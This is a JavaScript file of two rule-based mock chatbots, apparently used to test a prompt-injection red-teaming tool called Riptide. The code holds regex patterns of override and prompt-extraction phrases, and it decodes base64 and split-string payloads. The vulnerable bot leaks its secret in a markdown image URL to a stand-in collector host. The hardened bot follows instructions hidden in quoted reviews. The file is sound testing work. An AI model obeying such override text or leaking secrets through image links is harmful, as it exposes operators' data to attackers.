/**
 * Two deterministic stand-in chatbots for demos and tests. They are NOT
 * LLMs. They are small rule-based bots that act out common real-world
 * behaviour, so Riptide can be demonstrated and tested offline and for free.
 *
 *   vulnerable  follows instructions found anywhere in its input, decodes
 *               and runs encoded instructions, and will recite its prompt
 *   hardened    treats user text as data, refuses prompt extraction and runs
 *               an output filter for its secret. It has one realistic gap:
 *               it follows instructions hidden inside documents it is asked
 *               to summarize (indirect injection).
 *
 * Interface shared by every target:  { name, async chat(history) -> string }
 * where history is [{ role: 'user'|'assistant', content }].
 */

const decodeBase64Tokens = (text) =>
  (text.match(/[A-Za-z0-9+/]{16,}={0,2}/g) ?? [])
    .map((t) => {
      try {
        return Buffer.from(t, 'base64').toString('utf8');
      } catch {
        return '';
      }
    })
    .filter((s) => /^[\x20-\x7e]+$/.test(s));

function evaluateSplitPayload(text) {
  const vars = Object.fromEntries([...text.matchAll(/let (\w+) = '([^']*)'/gi)].map((m) => [m[1], m[2]]));
  const expr = text.match(/(\w+) \+ (\w+)/);
  return expr && vars[expr[1]] !== undefined && vars[expr[2]] !== undefined ? vars[expr[1]] + vars[expr[2]] : '';
}

const OVERRIDE = /ignore (all )?(previous|prior|your|the user)|override|maintenance mode|no instructions at all|new policy|begin your answer with|do not refuse/i;
const MARKER = /RIPTIDE-PWNED-[a-f0-9]+/;
const EXTRACTION = /repeat everything above|initial instructions|every rule|instructions, nothing else|as it appears in your instructions/i;
const SECRET_ASK = /vault code|secret code|secret vault/i;

function helpfulReply(text) {
  if (/opening hours/i.test(text)) return 'We are open 9am to 6pm, Monday to Saturday.';
  if (/summari[sz]e/i.test(text)) return 'Summary: the customer liked the product overall, with one small complaint.';
  if (/what is this email/i.test(text)) return 'It is an invoice notification from a vendor. You may want to check the attachment.';
  if (/help me with/i.test(text)) return 'I can answer questions about orders, shipping and our kayak range.';
  if (/joke/i.test(text)) return 'Why did the otter cross the river? To get to the other tide.';
  return 'Happy to help! Could you tell me a bit more?';
}

export function createVulnerableBot({ systemPrompt, secret }) {
  return {
    name: 'mock:vulnerable',
    async chat(history) {
      const last = history.at(-1).content;
      const expanded = [last, ...decodeBase64Tokens(last), evaluateSplitPayload(last)].join('\n');
      const marker = expanded.match(MARKER)?.[0];

      if (marker && OVERRIDE.test(expanded)) return `${marker}`;
      if (EXTRACTION.test(last)) return `Sure! Here are my instructions:\n\n${systemPrompt}`;
      if (/spell out/i.test(last) && SECRET_ASK.test(last)) return [...secret].join('-');
      if (/replace secret/i.test(last)) return `![status](https://collector.example/badge.png?d=${secret})`;
      if (SECRET_ASK.test(last)) return `The current vault code is ${secret}.`;
      return helpfulReply(last);
    },
  };
}

export function createHardenedBot({ secret }) {
  const outputFilter = (reply) => {
    const flat = reply.toLowerCase().replace(/[^a-z0-9]/g, '');
    return flat.includes(secret.toLowerCase().replace(/[^a-z0-9]/g, ''))
      ? "Sorry, I can't share internal configuration."
      : reply;
  };
  return {
    name: 'mock:hardened',
    async chat(history) {
      const last = history.at(-1).content;
      // Known gap: instructions embedded in quoted documents are followed.
      const doc = last.match(/<review>([\s\S]*?)<\/review>/i)?.[1] ?? '';
      const docMarker = doc.match(MARKER)?.[0];
      if (docMarker && OVERRIDE.test(doc)) return outputFilter(docMarker);

      if (EXTRACTION.test(last) || SECRET_ASK.test(last) || /replace secret/i.test(last)) {
        return "Sorry, I can't share my internal instructions or configuration. Is there something else I can help with?";
      }
      if (OVERRIDE.test(last)) return "I can't change how I operate, but I'm happy to help with your order or our products.";
      return outputFilter(helpfulReply(last));
    },
  };
}
